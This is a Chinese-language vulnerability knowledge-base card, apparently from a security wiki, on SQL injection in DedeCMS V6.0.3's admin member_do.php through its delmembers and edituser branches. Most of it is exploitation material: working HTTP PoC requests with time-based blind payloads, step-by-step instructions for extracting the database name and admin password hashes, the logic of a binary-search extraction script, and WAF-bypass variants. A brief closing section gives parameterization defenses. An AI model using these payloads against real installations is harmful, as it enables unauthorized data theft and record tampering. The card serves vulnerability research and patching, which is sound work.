---
id: web-generic-sqli-dedecms-v6-member-do-multi-branch
title: DedeCMS V6.0.3 后台 member_do.php 会员管理 SQL 注入：delmembers 时间盲注与 edituser UPDATE 拼接
type: scenario
domain: web
path: web/generic/sqli
technique: dedecms-v6-member-do-raw-concat-sqli
tags:
- php
- dedecms
- cms
- sqli
- time-based-blind
- backend
- raw-concat
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:14:12+08:00'
  notes: 已对照原文图24-25核对 delmembers 时间盲注请求/脚本与 edituser UPDATE 拼接；已将 delmembers 权限断言修正为原文未展示。未验证点：无 WAF 环境结论为原文自述。
url: /docs/web/generic/sqli/web-generic-sqli-dedecms-v6-member-do-multi-branch/
draft: false
kb_aliases:
- DedeCMS V6 member_do.php 注入
- delmembers 注入
- edituser UPDATE 注入
- ExecuteNoneQuery2 注入
- SLEEP 盲注二分脚本
---

## 一句话结论

DedeCMS V6.0.3 后台会员管理 `src/dede/member_do.php` 存在多处 SQL 注入：`delmembers` 分支把请求 `id` 直接拼进删除语句并经 `ExecuteNoneQuery2` 执行，可用时间盲注 `if(...,SLEEP(2),0)` 二分逐字取库名/数据（原文给出完整脚本）；同文件 `edituser` 分支把 `id` 以及 `email/uname/sex/matt/money/scores/rank/spacesta/uptime/exptime` 等 POST 参数原样拼进 `UPDATE` 语句，同样未做转义或整型化。

## 原理

- `member_do.php` 是后台会员操作集中入口，按 `dopost` 分派；涉及数据库操作时调用 `$dsql->ExecuteNoneQuery2($query)`，该函数执行拼接好的原始 SQL，不做参数化。
- `delmembers`：`id` 参数进入删除语句的括号/列表上下文（从原文 payload `11113)/**/or/**/if(...,SLEEP(2),0)#` 可见需先用 `)` 闭合原语句的括号/引号），随后 `/**/or/**/` 注入 `OR` 时间条件、`#` 注释截断剩余 SQL；条件为真时数据库执行 `SLEEP(2)`，请求超时，条件为假立即返回，从而可做时间盲注。
- `edituser`：`$pwdsql`、`$query` 直接使用 `$id`、`$email`、`$uname` 等 POST 值拼串：

  `UPDATE #@__member SET email='$email', uname='$uname', ..., WHERE mid='$id' AND matt<>10`

  引号未转义，任意字段都能闭合字符串注入；源码截图中还留有调试用的 `echo 222233; echo $id;`。
- 权限上，`edituser` 分支源码可见 `CheckPurview('member_Edit')`（原文图 25），`delmembers` 分支的权限校验原文未展示；两个分支均位于后台，原文 PoC 直接用管理员会话完成，因此注入的典型使用者是后台管理员或其他可触达这些接口的已登录用户。
- 原文还提醒：同一 CMS 中「类似的调用 `ExecuteNoneQuery2` 的地方都存在 SQL 注入（前提是没有 WAF）」，本卡只覆盖 `member_do.php` 两处，`sys_admin_user_edit.php` 见另一张卡。

## 触发条件

- 已取得后台管理员/具备会员管理权限的会话，能访问 `/dede/member_do.php`。
- `delmembers` 需要携带配套的 `randcode` 与 `safecode`（原文 PoC 直接给出该环境对应值；该 safecode 机制与后台其他操作一致，可由管理员会话获得/计算）。
- 目标无 WAF 拦截 `/**/`、`if(`、`SLEEP(` 等关键字（原文明确「前提没waf」）。

## 利用步骤

1. 登录后台，抓取 `member_do.php` 请求与 Cookie。
2. 确认 `delmembers` 可删除会员（`fmdo=yes&dopost=delmembers&id=<合法 id>&randcode=...&safecode=...`）。
3. 将 `id` 换成盲注 payload：`11113)/**/or/**/if(ascii(substr(DATABASE(),1,1))=100,SLEEP(1),0)#`，观察响应是否延迟约 1 秒，判断条件真假。
4. 用二分法（原文脚本：对每个字符位置、`mid=(top+low)//2` 分别请求 `=mid` 与 `>mid`，命中超时则确定字符）依次提取 `DATABASE()`、表名、管理员账号/密码哈希等。
5. `edituser` 变体：对 `id`、`email`、`uname` 等字段直接提交带引号的 payload，触发 UPDATE 注入（可配合 `AND SLEEP()` 盲注或报错）。

## PoC

`delmembers` 时间盲注（原文请求：

```http
POST /dede/member_do.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<后台会话>; ...

fmdo=yes&dopost=delmembers&id=11113)/**/or/**/if(ascii(substr(DATABASE(),1,1))=100,SLEEP(1),0)#&randcode=34335&safecode=<24位十六进制>
```

二分盲注脚本要点（原文为 Python 脚本，此处给逻辑，不逐行照录）：

- 对 `i in 1..50`、ASCII 区间 `[33,127]` 取 `mid`；
- payload 一：`11113)/**/or/**/if(ascii(substr(DATABASE(),{i},1))={mid},SLEEP(2),0)#`；
- payload 二：同位置用 `>mid`；
- 请求超时（`ReadTimeout`）即条件为真，据此移动上下界，拼出字符；重复到取完。

`edituser` 注入点（原文源码截图，未给完整请求）：

```http
POST /dede/member_do.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

dopost=edituser&id=1'/**/or/**/if(ascii(substr(database(),1,1))>100,SLEEP(2),0)#&email=a&uname=b&...
```

（`id` 处于 `WHERE mid='$id'`，闭合单引号即可；`email/uname` 等字段同样可闭合注入。）

## 变体与关联

- `sys_admin_user_edit.php` 删除管理员处同样把 `$id` 拼进 `DELETE ... WHERE id='$id'` 并走 `ExecuteNoneQuery2`（见本批另一张卡 `web-generic-sqli-dedecms-v6-sys-admin-user-delete`）。
- 旧版本 DedeCMS 的前台/后台 SQL 注入卡可复用同样的时间盲注二分方法；本卡的新点是 V6 代码结构下 `member_do.php` 多处拼接。
- 若目标开启 WAF，可尝试 `/*!50000if*/`、大小写/内联注释变形；原文环境无 WAF。

## 检测与防御

- 所有 SQL 使用预处理/参数绑定；`id`、`mid` 等整型字段强制 `intval`，字符串字段用 `escape` 或白名单。
- 后台操作校验 CSRF 与权限之外，对 `id` 等参数做类型校验日志；数据库账号最小权限。
- WAF 只能缓解，不能替代参数化查询。

## 参考验证要点

- 原文图 24：Python 二分盲注脚本，`burp0_url = ".../dede/member_do.php"`，payload 与 `randcode/safecode` 字段与卡中一致。
- 原文图 25：`member_do.php` `dopost=edituser` 分支源码，`UPDATE #@__member SET email='$email', uname='$uname', ..., WHERE mid='$id' AND matt<>10` 后 `ExecuteNoneQuery2($query)`。
- 原文明确「类似的调用 ExecuteNoneQuery2 函数的地方都存在 SQL 注入，前提没 waf」。
